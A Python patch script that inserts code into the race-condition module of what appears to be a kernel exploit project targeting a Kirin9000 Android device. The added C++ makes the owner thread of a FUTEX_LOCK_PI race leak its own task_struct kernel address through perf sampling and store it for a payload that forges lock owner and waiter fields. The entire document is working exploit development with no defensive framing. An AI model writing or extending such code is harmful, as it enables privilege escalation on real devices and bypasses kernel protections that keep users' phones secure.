"""P1 (take 2): owner thread leaks its own task_struct right after locking."""

p = r'E:\Kirin9000-43499\ghostlock-app\src\core\race\threads.cpp'
s = open(p, encoding='utf-8').read()

old = """        long lock_target = support::futex_op(
            &race->target_futex, FUTEX_LOCK_PI, 0, nullptr, nullptr, 0);
        if (lock_target != 0) pr_error("owner lock target errno=%d\\n", errno);"""
new = """        long lock_target = support::futex_op(
            &race->target_futex, FUTEX_LOCK_PI, 0, nullptr, nullptr, 0);
        if (lock_target != 0) pr_error("owner lock target errno=%d\\n", errno);
        /* P1: perf sampling exposes sp_el0 (== current) of this very thread, so
         * the owner publishes its own task_struct for the payload to use as
         * lock->owner / waiter->task. */
        {
            const uintptr_t self_task = attack::perf_find_task();
            race->owner_task.store(self_task);
            pr_info("[p1] owner task=0x%016zx\\n", static_cast<size_t>(self_task));
        }"""
assert old in s
s = s.replace(old, new, 1)
open(p, 'w', encoding='utf-8', newline='\n').write(s)
print('owner_thread leaks its task_struct')
